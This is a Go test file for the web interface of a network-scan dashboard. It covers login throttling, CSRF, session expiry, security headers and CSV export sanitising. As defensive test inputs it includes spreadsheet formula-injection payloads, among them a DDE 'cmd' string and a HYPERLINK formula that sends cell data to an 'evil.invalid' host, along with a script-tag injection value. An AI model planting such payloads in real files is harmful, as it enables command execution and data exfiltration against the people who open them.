package web

import (
	"encoding/csv"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/donovan-jasper/luftweht/internal/core"
)

const testPassword = "correct horse battery"

var (
	hashOnce sync.Once
	hashed   string
)

func testHash(t *testing.T) string {
	t.Helper()
	hashOnce.Do(func() {
		h, err := HashPassword(testPassword)
		if err != nil {
			t.Fatal(err)
		}
		hashed = h
	})
	return hashed
}

type env struct {
	t     *testing.T
	store *fakeStore
	srv   *server
	now   time.Time
}

func newEnv(t *testing.T) *env {
	t.Helper()
	f := newFake()
	f.users["alice"] = [2]string{testHash(t), "admin"}
	f.users["bob"] = [2]string{testHash(t), "member"}
	e := &env{t: t, store: f, now: time.Date(2026, 12, 31, 12, 0, 0, 0, time.UTC)}
	e.srv = New(f, Options{Engagement: "acme", SecureCookies: true}).(*server)
	e.srv.now = func() time.Time { return e.now }
	return e
}

type req struct {
	method, path, body, csrf, remote, ctype string
	cookie                                  *http.Cookie
}

func (e *env) do(r req) *httptest.ResponseRecorder {
	h := httptest.NewRequest(r.method, r.path, strings.NewReader(r.body))
	if r.cookie != nil {
		h.AddCookie(r.cookie)
	}
	if r.csrf != "" {
		h.Header.Set("X-CSRF-Token", r.csrf)
	}
	if r.remote != "" {
		h.RemoteAddr = r.remote
	}
	if r.method == http.MethodPost {
		ct := r.ctype
		if ct == "" {
			ct = "application/json"
		}
		h.Header.Set("Content-Type", ct)
	}
	w := httptest.NewRecorder()
	e.srv.ServeHTTP(w, h)
	return w
}

type client struct {
	e      *env
	cookie *http.Cookie
	csrf   string
}

func (e *env) tryLogin(name, password, remote string) *httptest.ResponseRecorder {
	body, _ := json.Marshal(map[string]string{"name": name, "password": password})
	return e.do(req{method: "POST", path: "/api/login", body: string(body), remote: remote})
}

func (e *env) login(name string) *client {
	e.t.Helper()
	w := e.tryLogin(name, testPassword, "")
	if w.Code != 200 {
		e.t.Fatalf("login %s: %d %s", name, w.Code, w.Body)
	}
	var me struct{ CSRF string }
	decode(e.t, w, &me)
	cs := w.Result().Cookies()
	if len(cs) != 1 || me.CSRF == "" {
		e.t.Fatalf("login gave cookies %v csrf %q", cs, me.CSRF)
	}
	return &client{e: e, cookie: cs[0], csrf: me.CSRF}
}

func (c *client) get(path string) *httptest.ResponseRecorder {
	return c.e.do(req{method: "GET", path: path, cookie: c.cookie})
}

func (c *client) post(path, body string) *httptest.ResponseRecorder {
	return c.e.do(req{method: "POST", path: path, body: body, cookie: c.cookie, csrf: c.csrf})
}

func decode(t *testing.T, w *httptest.ResponseRecorder, v any) {
	t.Helper()
	if err := json.Unmarshal(w.Body.Bytes(), v); err != nil {
		t.Fatalf("bad JSON %q: %v", w.Body, err)
	}
}

func host(addr string, label core.Label, names ...string) core.Host {
	return core.Host{Addr: netip.MustParseAddr(addr), Label: label, Names: names}
}

func TestEveryAPIRouteNeedsASession(t *testing.T) {
	e := newEnv(t)
	routes := []req{
		{method: "POST", path: "/api/logout"},
		{method: "GET", path: "/api/me"},
		{method: "GET", path: "/api/summary"},
		{method: "GET", path: "/api/subnets"},
		{method: "GET", path: "/api/hosts"},
		{method: "GET", path: "/api/hosts/10.0.0.1"},
		{method: "GET", path: "/api/services"},
		{method: "GET", path: "/api/events"},
		{method: "GET", path: "/api/stream"},
		{method: "POST", path: "/api/hosts/10.0.0.1/notes", body: `{"text":"x"}`},
		{method: "POST", path: "/api/pause", body: `{"paused":true}`},
		{method: "GET", path: "/api/export.csv"},
		{method: "GET", path: "/api/export.json"},
		{method: "GET", path: "/api/nothing"},
		{method: "GET", path: "/api/login"},
	}
	for _, r := range routes {
		r.csrf = "guess"
		for _, cookie := range []*http.Cookie{nil, {Name: cookieName, Value: "forged"}} {
			r.cookie = cookie
			if w := e.do(r); w.Code != http.StatusUnauthorized {
				t.Errorf("%s %s cookie=%v: got %d, want 401", r.method, r.path, cookie != nil, w.Code)
			}
		}
	}
	if e.store.paused {
		t.Fatal("paused without a session")
	}
}

func TestStaticFilesNeedNoSession(t *testing.T) {
	e := newEnv(t)
	for path, ctype := range map[string]string{
		"/":          "text/html",
		"/app.js":    "text/javascript",
		"/style.css": "text/css",
	} {
		w := e.do(req{method: "GET", path: path})
		if w.Code != 200 || !strings.HasPrefix(w.Header().Get("Content-Type"), ctype) {
			t.Errorf("%s: %d %q", path, w.Code, w.Header().Get("Content-Type"))
		}
	}
	for _, path := range []string{"/other", "/static/app.js", "/web.go", "/../web.go"} {
		if w := e.do(req{method: "GET", path: path}); w.Code == 200 {
			t.Errorf("%s served", path)
		}
	}
}

func TestSecurityHeaders(t *testing.T) {
	e := newEnv(t)
	c := e.login("alice")
	for name, w := range map[string]*httptest.ResponseRecorder{
		"page":   e.do(req{method: "GET", path: "/"}),
		"denied": e.do(req{method: "GET", path: "/api/summary"}),
		"api":    c.get("/api/summary"),
		"csv":    c.get("/api/export.csv"),
		"404":    e.do(req{method: "GET", path: "/nope"}),
	} {
		h := w.Header()
		csp := h.Get("Content-Security-Policy")
		for _, want := range []string{"default-src 'none'", "script-src 'self'", "style-src 'self'", "frame-ancestors 'none'", "base-uri 'none'"} {
			if !strings.Contains(csp, want) {
				t.Errorf("%s: CSP %q lacks %q", name, csp, want)
			}
		}
		if strings.Contains(csp, "unsafe") {
			t.Errorf("%s: CSP allows unsafe content: %q", name, csp)
		}
		for k, v := range map[string]string{
			"X-Content-Type-Options": "nosniff",
			"X-Frame-Options":        "DENY",
			"Referrer-Policy":        "no-referrer",
			"Cache-Control":          "no-store",
		} {
			if h.Get(k) != v {
				t.Errorf("%s: %s = %q, want %q", name, k, h.Get(k), v)
			}
		}
	}
}

func TestLoginAndLogout(t *testing.T) {
	e := newEnv(t)
	c := e.login("alice")
	ck := c.cookie
	if ck.Name != cookieName || !ck.HttpOnly || !ck.Secure || ck.SameSite != http.SameSiteStrictMode || ck.Path != "/" {
		t.Fatalf("weak cookie: %+v", ck)
	}
	if !e.store.audited("alice: login") {
		t.Error("login not audited")
	}
	var me struct{ Name, Role, CSRF, Engagement string }
	decode(t, c.get("/api/me"), &me)
	if me.Name != "alice" || me.Role != "admin" || me.CSRF != c.csrf || me.Engagement != "acme" {
		t.Errorf("me = %+v", me)
	}
	if w := c.post("/api/logout", ""); w.Code != 200 {
		t.Fatalf("logout: %d %s", w.Code, w.Body)
	}
	if w := c.get("/api/me"); w.Code != 401 {
		t.Errorf("session alive after logout: %d", w.Code)
	}
}

func TestInsecureCookieForDevelopment(t *testing.T) {
	e := newEnv(t)
	e.srv.opts.SecureCookies = false
	if e.login("alice").cookie.Secure {
		t.Error("Secure set although SecureCookies is false")
	}
}

func TestBadLogins(t *testing.T) {
	e := newEnv(t)
	wrong := e.tryLogin("alice", "wrong password here", "")
	unknown := e.tryLogin("mallory", "wrong password here", "")
	if wrong.Code != 401 || unknown.Code != 401 || wrong.Body.String() != unknown.Body.String() {
		t.Errorf("wrong=%d %s unknown=%d %s", wrong.Code, wrong.Body, unknown.Code, unknown.Body)
	}
	if !e.store.audited("alice: login failed") {
		t.Error("failed login not audited")
	}
	form := e.do(req{method: "POST", path: "/api/login", ctype: "text/plain",
		body: `{"name":"alice","password":"` + testPassword + `"}`})
	if form.Code != 415 || len(form.Result().Cookies()) != 0 {
		t.Errorf("cross-site style login: %d", form.Code)
	}
	huge := e.do(req{method: "POST", path: "/api/login", body: `{"name":"` + strings.Repeat("a", 1<<20) + `"}`})
	if huge.Code != 400 {
		t.Errorf("huge body: %d", huge.Code)
	}
}

func TestLoginThrottle(t *testing.T) {
	e := newEnv(t)
	const attacker = "100.64.0.9:5000"
	for i := range 5 {
		if w := e.tryLogin("alice", "wrong password here", attacker); w.Code != 401 {
			t.Fatalf("attempt %d: %d", i+1, w.Code)
		}
	}
	w := e.tryLogin("alice", testPassword, "100.64.0.9:6000")
	if w.Code != 429 || w.Header().Get("Retry-After") == "" {
		t.Fatalf("locked pair: %d, Retry-After %q", w.Code, w.Header().Get("Retry-After"))
	}
	if w := e.tryLogin("Alice", testPassword, attacker); w.Code != 429 {
		t.Errorf("case change escapes the lock: %d", w.Code)
	}
	if w := e.tryLogin("alice", testPassword, "100.64.0.10:5000"); w.Code != 200 {
		t.Errorf("another address is locked: %d", w.Code)
	}
	if w := e.tryLogin("bob", testPassword, attacker); w.Code != 200 {
		t.Errorf("another name is locked: %d", w.Code)
	}
	e.now = e.now.Add(15*time.Minute + time.Second)
	if w := e.tryLogin("alice", testPassword, attacker); w.Code != 200 {
		t.Errorf("still locked after 15 minutes: %d", w.Code)
	}
}

func TestLoginThrottleStopsSpraying(t *testing.T) {
	e := newEnv(t)
	const attacker = "100.64.0.9:5000"
	for i := range maxFailuresPerAddress {
		e.tryLogin(string(rune('a'+i%26))+"user", "wrong password here", attacker)
	}
	if w := e.tryLogin("alice", testPassword, attacker); w.Code != 429 {
		t.Errorf("address not locked after %d failures: %d", maxFailuresPerAddress, w.Code)
	}
}

func TestConcurrentGuessesDoNotPassTheLimit(t *testing.T) {
	e := newEnv(t)
	var wg sync.WaitGroup
	codes := make(chan int, 30)
	for range 30 {
		wg.Go(func() { codes <- e.tryLogin("alice", "wrong password here", "100.64.0.9:1").Code })
	}
	wg.Wait()
	close(codes)
	tried := 0
	for c := range codes {
		if c == 401 {
			tried++
		}
	}
	if tried > 5 {
		t.Errorf("%d guesses were checked, limit is 5", tried)
	}
}

func TestSessionEnds(t *testing.T) {
	e := newEnv(t)
	c := e.login("bob")
	e.now = e.now.Add(sessionTTL + time.Second)
	if w := c.get("/api/me"); w.Code != 401 {
		t.Errorf("expired session: %d", w.Code)
	}
	c = e.login("bob")
	e.store.CreateUser("bob", "$argon2id$changed", "member")
	if w := c.get("/api/me"); w.Code != 401 {
		t.Errorf("session survives a password change: %d", w.Code)
	}
	c = e.login("alice")
	delete(e.store.users, "alice")
	if w := c.get("/api/me"); w.Code != 401 {
		t.Errorf("session survives a removed user: %d", w.Code)
	}
}

func TestPostsNeedCSRF(t *testing.T) {
	e := newEnv(t)
	c := e.login("alice")
	e.store.add(host("10.0.0.1", core.LabelConfirmed), nil, nil)
	other := e.login("bob")
	for _, r := range []req{
		{path: "/api/logout"},
		{path: "/api/pause", body: `{"paused":true}`},
		{path: "/api/hosts/10.0.0.1/notes", body: `{"text":"x"}`},
	} {
		for _, token := range []string{"", "wrong", other.csrf} {
			r.method, r.cookie, r.csrf = "POST", c.cookie, token
			if w := e.do(r); w.Code != 403 {
				t.Errorf("%s with token %q: %d", r.path, token, w.Code)
			}
		}
	}
	if e.store.paused || len(e.store.notes) != 0 {
		t.Error("state changed without CSRF")
	}
	if c.get("/api/me").Code != 200 {
		t.Error("logged out without CSRF")
	}
}

func TestPauseIsAdminOnly(t *testing.T) {
	e := newEnv(t)
	if w := e.login("bob").post("/api/pause", `{"paused":true,"note":"lunch"}`); w.Code != 403 || e.store.paused {
		t.Fatalf("member paused: %d", w.Code)
	}
	admin := e.login("alice")
	if w := admin.post("/api/pause", `{"paused":true,"note":"client asked"}`); w.Code != 200 {
		t.Fatalf("admin pause: %d %s", w.Code, w.Body)
	}
	if !e.store.paused || !strings.Contains(e.store.pauseNote, "client asked") || !strings.Contains(e.store.pauseNote, "alice") {
		t.Errorf("paused=%v note=%q", e.store.paused, e.store.pauseNote)
	}
	if !e.store.audited("alice: pause") {
		t.Error("pause not audited")
	}
	admin.post("/api/pause", `{"paused":false}`)
	if e.store.paused || e.store.pauseNote != "" || !e.store.audited("alice: resume") {
		t.Errorf("resume: paused=%v note=%q", e.store.paused, e.store.pauseNote)
	}
	if w := admin.post("/api/pause", `{}`); w.Code != 400 {
		t.Errorf("pause without a value: %d", w.Code)
	}
}

func TestRoleIsReadFresh(t *testing.T) {
	e := newEnv(t)
	c := e.login("alice")
	e.store.CreateUser("alice", testHash(t), "member")
	if w := c.post("/api/pause", `{"paused":true}`); w.Code != 403 {
		t.Errorf("demoted admin can still pause: %d", w.Code)
	}
}

func TestSummarySubnetsServicesEvents(t *testing.T) {
	e := newEnv(t)
	e.store.summary = core.Summary{InScope: 256, Revision: 7, Labels: map[core.Label]int{core.LabelConfirmed: 2}}
	e.store.subnets = []core.SubnetSummary{{Prefix: netip.MustParsePrefix("10.0.0.0/24"), Total: 256}}
	e.store.services = []core.Service{{Port: "445/tcp", Service: "microsoft-ds", Hosts: 3}}
	for i := int64(1); i <= 5; i++ {
		e.store.events = append(e.store.events, core.Event{ID: i, Message: "m"})
	}
	c := e.login("bob")
	var s core.Summary
	decode(t, c.get("/api/summary"), &s)
	if s.Revision != 7 || s.Engagement != "acme" || s.Labels[core.LabelConfirmed] != 2 {
		t.Errorf("summary %+v", s)
	}
	var nets []core.SubnetSummary
	decode(t, c.get("/api/subnets"), &nets)
	var svc []core.Service
	decode(t, c.get("/api/services"), &svc)
	if len(nets) != 1 || len(svc) != 1 || svc[0].Port != "445/tcp" {
		t.Errorf("subnets %v services %v", nets, svc)
	}
	var ev []core.Event
	decode(t, c.get("/api/events?after=2&limit=2"), &ev)
	if len(ev) != 2 || ev[0].ID != 3 {
		t.Errorf("events %v", ev)
	}
	if w := c.get("/api/events?after=x"); w.Code != 400 {
		t.Errorf("bad after: %d", w.Code)
	}
}

func TestEmptyListsAreArrays(t *testing.T) {
	c := newEnv(t).login("bob")
	for _, p := range []string{"/api/subnets", "/api/services", "/api/events"} {
		if got := strings.TrimSpace(c.get(p).Body.String()); got != "[]" {
			t.Errorf("%s = %q", p, got)
		}
	}
	if got := c.get("/api/hosts").Body.String(); !strings.Contains(got, `"hosts":[]`) {
		t.Errorf("hosts = %q", got)
	}
}

func TestStoreErrorsAreNotLeaked(t *testing.T) {
	e := newEnv(t)
	c := e.login("bob")
	e.store.fail = errors.New("disk /secret/path broke")
	for _, p := range []string{"/api/summary", "/api/hosts", "/api/subnets", "/api/services", "/api/events", "/api/export.csv", "/api/export.json"} {
		if w := c.get(p); w.Code != 500 || strings.Contains(w.Body.String(), "secret") {
			t.Errorf("%s: %d %s", p, w.Code, w.Body)
		}
	}
}

type hostPage struct {
	Hosts  []core.Host
	Total  int
	Limit  int
	Offset int
}

func TestHostFilters(t *testing.T) {
	e := newEnv(t)
	c := e.login("bob")
	c.get("/api/hosts?q=+web+&label=unconfirmed&subnet=10.0.0.7/24&port=445/tcp&mismatch=seen_unrecorded&outofscope=1&limit=50&offset=100")
	want := core.HostFilter{
		Query: "web", Label: core.LabelUnconfirmed, Subnet: netip.MustParsePrefix("10.0.0.0/24"),
		OpenPort: "445/tcp", Mismatch: "seen_unrecorded", OutOfScope: true, Limit: 50, Offset: 100,
		SilentLast: true,
	}
	if e.store.lastFilter != want {
		t.Errorf("filter %+v, want %+v", e.store.lastFilter, want)
	}
	c.get("/api/hosts?port=53")
	if e.store.lastFilter.OpenPort != "53/tcp" || e.store.lastFilter.Limit != 200 {
		t.Errorf("filter %+v", e.store.lastFilter)
	}
	c.get("/api/hosts?limit=1000000")
	if e.store.lastFilter.Limit != maxLimit {
		t.Errorf("limit not capped: %d", e.store.lastFilter.Limit)
	}
	for _, bad := range []string{"label=nope", "subnet=10.0.0.0", "port=0", "port=70000/tcp", "port=80/icmp",
		"mismatch=x", "outofscope=maybe", "limit=-1", "limit=x", "offset=-1", "sort=shoe", "order=sideways"} {
		if w := c.get("/api/hosts?" + bad); w.Code != 400 {
			t.Errorf("%s: %d", bad, w.Code)
		}
	}
}

func TestHostSorting(t *testing.T) {
	e := newEnv(t)
	// The store hands out small pages: sorting must still see every match.
	e.store.maxLimit = 2
	for _, h := range []struct{ addr, name string }{
		{"10.0.0.2", "charlie"}, {"10.0.0.10", "alpha"}, {"10.0.0.1", ""}, {"10.0.0.9", "Bravo"},
	} {
		x := host(h.addr, core.LabelConfirmed)
		if h.name != "" {
			x.Names = []string{h.name}
		}
		e.store.add(x, nil, nil)
	}
	c := e.login("bob")
	order := func(query string) string {
		var p hostPage
		decode(t, c.get("/api/hosts?"+query), &p)
		var out []string
		for _, h := range p.Hosts {
			out = append(out, h.Addr.String()[len("10.0.0."):])
		}
		if p.Total != 4 {
			t.Errorf("%s: total %d", query, p.Total)
		}
		return strings.Join(out, " ")
	}
	for query, want := range map[string]string{
		"sort=addr":                       "1 2 9 10",
		"sort=addr&order=desc":            "10 9 2 1",
		"sort=name":                       "10 9 2 1",
		"sort=name&order=desc":            "2 9 10 1",
		"sort=addr&limit=2&offset=1":      "2 9",
		"sort=addr&limit=2&offset=999999": "",
	} {
		if got := order(query); got != want {
			t.Errorf("%s: got %q, want %q", query, got, want)
		}
	}
}

func TestHostDetail(t *testing.T) {
	e := newEnv(t)
	e.store.add(host("10.0.0.1", core.LabelConfirmed, "<script>alert(1)</script>"),
		[]core.Evidence{{Source: "nmap:ping", Kind: core.KindAnswered}},
		[]core.Port{{Proto: "tcp", Number: 445, State: core.StateOpen}})
	e.store.add(host("fe80::1%en0", core.LabelUnconfirmed), nil, nil)
	c := e.login("bob")
	w := c.get("/api/hosts/10.0.0.1")
	if w.Code != 200 || !strings.HasPrefix(w.Header().Get("Content-Type"), "application/json") {
		t.Fatalf("%d %s", w.Code, w.Body)
	}
	if strings.Contains(w.Body.String(), "<script>") {
		t.Error("markup not escaped in JSON")
	}
	var d struct {
		Host     core.Host
		Evidence []core.Evidence
		Ports    []core.Port
		Notes    []core.Note
	}
	decode(t, w, &d)
	if len(d.Evidence) != 1 || len(d.Ports) != 1 || d.Notes == nil || d.Host.Names[0] != "<script>alert(1)</script>" {
		t.Errorf("detail %+v", d)
	}
	if w := c.get("/api/hosts/fe80::1%25en0"); w.Code != 200 {
		t.Errorf("zoned address: %d", w.Code)
	}
	if w := c.get("/api/hosts/10.9.9.9"); w.Code != 404 {
		t.Errorf("unknown host: %d", w.Code)
	}
	if w := c.get("/api/hosts/banana"); w.Code != 400 {
		t.Errorf("bad address: %d", w.Code)
	}
	// A store may answer an unknown address with an empty result instead of an error.
	e.store.details[netip.MustParseAddr("10.9.9.8")] = core.HostDetail{}
	if w := c.get("/api/hosts/10.9.9.8"); w.Code != 404 {
		t.Errorf("empty host: %d", w.Code)
	}
}

func TestNotes(t *testing.T) {
	e := newEnv(t)
	e.store.add(host("10.0.0.1", core.LabelConfirmed), nil, nil)
	c := e.login("bob")
	a := netip.MustParseAddr("10.0.0.1")
	if w := c.post("/api/hosts/10.0.0.1/notes", `{"text":"  printer on floor 2 ","user":"alice"}`); w.Code != 200 {
		t.Fatalf("%d %s", w.Code, w.Body)
	}
	if n := e.store.notes[a]; len(n) != 1 || n[0].User != "bob" || n[0].Text != "printer on floor 2" {
		t.Errorf("notes %+v", n)
	}
	if !e.store.audited("bob: note 10.0.0.1") {
		t.Error("note not audited")
	}
	for body, code := range map[string]int{
		`{"text":"   "}`: 400,
		`not json`:       400,
		`{"text":"` + strings.Repeat("a", maxNote+1) + `"}`: 400,
	} {
		if w := c.post("/api/hosts/10.0.0.1/notes", body); w.Code != code {
			t.Errorf("%.20s: %d, want %d", body, w.Code, code)
		}
	}
	if w := c.post("/api/hosts/10.9.9.9/notes", `{"text":"x"}`); w.Code != 404 {
		t.Errorf("note on unknown host: %d", w.Code)
	}
	if len(e.store.notes[a]) != 1 {
		t.Error("rejected note stored")
	}
}

func TestCSVCell(t *testing.T) {
	for in, want := range map[string]string{
		"":                "",
		"web01":           "web01",
		"=cmd|' /C x'!A0": "'=cmd|' /C x'!A0",
		"+1":              "'+1",
		"-1":              "'-1",
		"@SUM(A1)":        "'@SUM(A1)",
		"  =1":            "'  =1",
		"\t=1":            "' =1",
		"\r\n=1":          "'  =1",
		"\uff1d1":         "'\uff1d1",
		"a\nb":            "a b",
		"x\x00y":          "x y",
	} {
		if got := csvCell(in); got != want {
			t.Errorf("csvCell(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestExports(t *testing.T) {
	e := newEnv(t)
	// A small store page must not truncate an export.
	e.store.maxLimit = 1
	evil := host("10.0.0.1", core.LabelConfirmed, "=HYPERLINK(\"http://evil\")", "ok")
	evil.MACs = []string{"aa:bb:cc:dd:ee:ff"}
	evil.Sources = []string{"+dns", "nmap:ping"}
	evil.OpenPorts = []string{"445/tcp", "80/tcp"}
	e.store.add(evil, nil, nil)
	e.store.add(host("10.0.0.2", core.LabelLikelyFalse, "@x"), nil, nil)
	e.store.add(host("10.0.0.3", core.LabelRecordedSilent, "a;=1+1"), nil, nil)
	out := host("172.16.0.1", core.LabelRecordedSilent, "-2")
	out.OutOfScope = true
	e.store.add(out, nil, nil)
	c := e.login("bob")

	w := c.get("/api/export.csv")
	if w.Code != 200 || !strings.HasPrefix(w.Header().Get("Content-Type"), "text/csv") ||
		!strings.Contains(w.Header().Get("Content-Disposition"), `attachment; filename="acme-hosts.csv"`) {
		t.Fatalf("%d %v", w.Code, w.Header())
	}
	rows, err := csv.NewReader(strings.NewReader(w.Body.String())).ReadAll()
	if err != nil {
		t.Fatal(err)
	}
	if len(rows) != 5 {
		t.Fatalf("got %d rows, want header and 4 hosts:\n%s", len(rows), w.Body)
	}
	for _, row := range rows {
		for _, cell := range row {
			if cell != "" && strings.ContainsRune("=+-@", rune(cell[0])) {
				t.Errorf("formula cell %q", cell)
			}
		}
	}
	if !strings.Contains(w.Body.String(), `"a,=1+1"`) {
		t.Errorf("semicolon value not replaced:\n%s", w.Body)
	}
	if !strings.Contains(w.Body.String(), `"'=HYPERLINK(""http://evil"") ok"`) {
		t.Errorf("hostile name not neutralised:\n%s", w.Body)
	}
	if !e.store.audited("bob: export csv") {
		t.Error("export not audited")
	}

	var doc struct {
		Engagement string
		Hosts      []core.Host
	}
	decode(t, c.get("/api/export.json"), &doc)
	if doc.Engagement != "acme" || len(doc.Hosts) != 4 || !e.store.audited("bob: export json") {
		t.Errorf("json export %+v", doc)
	}
	// A filtered export holds only what matches.
	decode(t, c.get("/api/export.json?label=likely_false"), &doc)
	if len(doc.Hosts) != 1 || doc.Hosts[0].Addr.String() != "10.0.0.2" {
		t.Errorf("filtered export %+v", doc.Hosts)
	}
}

// What a scanned machine says of its services and in scripts is exported inert.
func TestExportsCarryServicesAndScripts(t *testing.T) {
	e := newEnv(t)
	h := host("10.0.0.1", core.LabelConfirmed)
	h.OpenPorts = []string{"80/tcp"}
	e.store.add(h, nil, []core.Port{
		{Addr: h.Addr, Proto: "tcp", Number: 80, State: core.StateOpen, Service: "=http", Product: "+nginx", Version: "1.2;=3",
			Scripts: []core.Script{{ID: "http-title", Output: "=1+1\n;@x"}}},
		{Addr: h.Addr, Proto: "tcp", Number: 81, State: core.StateClosed, Service: "closed-one"},
	})
	c := e.login("bob")

	w := c.get("/api/export.csv")
	rows, err := csv.NewReader(strings.NewReader(w.Body.String())).ReadAll()
	if err != nil || len(rows) != 2 {
		t.Fatalf("%v\n%s", err, w.Body)
	}
	cell := func(name string) string { return rows[1][slices.Index(rows[0], name)] }
	if got := cell("services"); got != "80/tcp =http +nginx 1.2,=3" {
		t.Errorf("services %q", got)
	}
	if got := cell("scripts"); got != "80/tcp http-title: =1+1 ,@x" {
		t.Errorf("scripts %q", got)
	}
	for _, line := range strings.Split(strings.TrimSpace(w.Body.String()), "\r\n") {
		for _, sep := range ";,\t" {
			for _, cell := range excelCells(line, sep) {
				if cell != "" && strings.ContainsRune("=+-@", rune(cell[0])) {
					t.Errorf("split on %q: formula cell %q", sep, cell)
				}
			}
		}
	}

	var doc struct {
		Hosts []struct {
			Addr  string
			Ports []core.Port
		}
	}
	decode(t, c.get("/api/export.json"), &doc)
	if len(doc.Hosts) != 1 || doc.Hosts[0].Addr != "10.0.0.1" || len(doc.Hosts[0].Ports) != 1 ||
		doc.Hosts[0].Ports[0].Product != "+nginx" || len(doc.Hosts[0].Ports[0].Scripts) != 1 {
		t.Errorf("json export %+v", doc)
	}
}

func TestExportRefusedWhenItCannotBeAudited(t *testing.T) {
	e := newEnv(t)
	e.store.add(host("10.0.0.1", core.LabelConfirmed), nil, nil)
	c := e.login("bob")
	e.store.auditFail = errors.New("read only")
	for _, p := range []string{"/api/export.csv", "/api/export.json"} {
		if w := c.get(p); w.Code != 500 || strings.Contains(w.Body.String(), "10.0.0.1") {
			t.Errorf("%s: %d %s", p, w.Code, w.Body)
		}
	}
}

func TestPasswords(t *testing.T) {
	if _, err := HashPassword("elevenchars"); err == nil {
		t.Error("11 characters accepted")
	}
	if _, err := HashPassword("éééééééééééé"); err != nil {
		t.Error("12 characters refused:", err)
	}
	if _, err := HashPassword(strings.Repeat("a", maxPassword+1)); err == nil {
		t.Error("oversized password accepted")
	}
	h := testHash(t)
	if !strings.HasPrefix(h, "$argon2id$v=19$") || strings.Contains(h, testPassword) {
		t.Errorf("hash %q", h)
	}
	again, err := HashPassword(testPassword)
	if err != nil || again == h {
		t.Error("hash is not salted")
	}
	if !CheckPassword(h, testPassword) || CheckPassword(h, testPassword+"x") || CheckPassword(h, "") {
		t.Error("check is wrong")
	}
	parts := strings.Split(h, "$")
	for _, bad := range []string{"", "x", "$argon2id$", testPassword,
		strings.Replace(h, "argon2id", "argon2i", 1),
		strings.Replace(h, "v=19", "v=18", 1),
		strings.Replace(h, "t=3", "t=0", 1),
		strings.Replace(h, "p=4", "p=0", 1),
		strings.Replace(h, "m=65536", "m=4000000000", 1),
		strings.Join(append(parts[:5:5], ""), "$"),
		h + "$extra",
	} {
		if CheckPassword(bad, testPassword) {
			t.Errorf("accepted %q", bad)
		}
	}
}

// Scanned text reaches the page only as text, and the page must work under a
// policy that forbids inline script and style. The page is built from ui/src, so
// that is where markup injection is looked for.
func TestStaticFilesAreSafe(t *testing.T) {
	read := func(name string) string {
		b, err := static.ReadFile("static/" + name)
		if err != nil {
			t.Fatal(err)
		}
		return string(b)
	}
	js, html, css := read("app.js"), read("index.html"), read("style.css")
	for _, banned := range []string{"eval(", "new Function", "document.write"} {
		if strings.Contains(js, banned) {
			t.Errorf("app.js uses %s", banned)
		}
	}
	sources, err := filepath.Glob("ui/src/*")
	if err != nil || len(sources) == 0 {
		t.Fatalf("no page sources: %v", err)
	}
	for _, name := range sources {
		src, err := os.ReadFile(name)
		if err != nil {
			t.Fatal(err)
		}
		for _, banned := range []string{"v-html", "innerHTML", "outerHTML", "insertAdjacentHTML", "DOMParser"} {
			if strings.Contains(string(src), banned) && !strings.Contains(string(src), "no "+banned) {
				t.Errorf("%s uses %s", name, banned)
			}
		}
	}
	for _, re := range []string{`(?i)\sstyle=`, `(?i)\son[a-z]+=`, `(?i)<style`, `(?i)<script[^>]*>[^<]`} {
		if m := regexp.MustCompile(re).FindString(html); m != "" {
			t.Errorf("index.html has inline code the policy blocks: %q", m)
		}
	}
	for name, body := range map[string]string{"index.html": html, "style.css": css} {
		if strings.Contains(body, "http://") || strings.Contains(body, "https://") {
			t.Errorf("%s loads something from outside", name)
		}
	}
}

// An export must say which client it belongs to even when the command gave no
// engagement name, so that two clients' files cannot be mistaken for each other.
func TestExportFallsBackToTheStoredEngagement(t *testing.T) {
	e := newEnv(t)
	e.srv.opts.Engagement = ""
	e.store.summary = core.Summary{Engagement: "globex 2026"}
	e.store.add(host("10.0.0.1", core.LabelConfirmed), nil, nil)
	c := e.login("bob")
	w := c.get("/api/export.csv")
	if got := w.Header().Get("Content-Disposition"); !strings.Contains(got, `filename="globex-2026-hosts.csv"`) {
		t.Errorf("csv name %q", got)
	}
	var doc struct{ Engagement string }
	decode(t, c.get("/api/export.json"), &doc)
	if doc.Engagement != "globex 2026" {
		t.Errorf("json engagement %q", doc.Engagement)
	}
}

// excelCells splits a line as a spreadsheet does with the given separator: a
// quote opens a quoted part only at the start of a cell.
func excelCells(line string, sep rune) []string {
	var cells []string
	var cell strings.Builder
	quoted, start := false, true
	r := []rune(line)
	for i := 0; i < len(r); i++ {
		switch {
		case start && r[i] == '"':
			quoted, start = true, false
		case quoted && r[i] == '"' && i+1 < len(r) && r[i+1] == '"':
			cell.WriteRune('"')
			i++
		case quoted && r[i] == '"':
			quoted = false
		case !quoted && r[i] == sep:
			cells = append(cells, cell.String())
			cell.Reset()
			start = true
		default:
			cell.WriteRune(r[i])
			start = false
		}
	}
	return append(cells, cell.String())
}

// Many European spreadsheets split on ";" and then honor only the first quoted
// field of a line.
func TestExportIsInertWhenSplitOnSemicolons(t *testing.T) {
	e := newEnv(t)
	e.store.add(host("10.0.0.1", core.LabelConfirmed, `x;=HYPERLINK("http://evil.invalid/?"&A1)`, "x;=1+41;y", `a";@b`), nil, nil)
	w := e.login("bob").get("/api/export.csv")
	for _, line := range strings.Split(strings.TrimSpace(w.Body.String()), "\r\n") {
		for _, sep := range ";,\t" {
			for _, cell := range excelCells(line, sep) {
				if cell != "" && strings.ContainsRune("=+-@", rune(cell[0])) {
					t.Errorf("split on %q: formula cell %q", sep, cell)
				}
			}
		}
	}
}
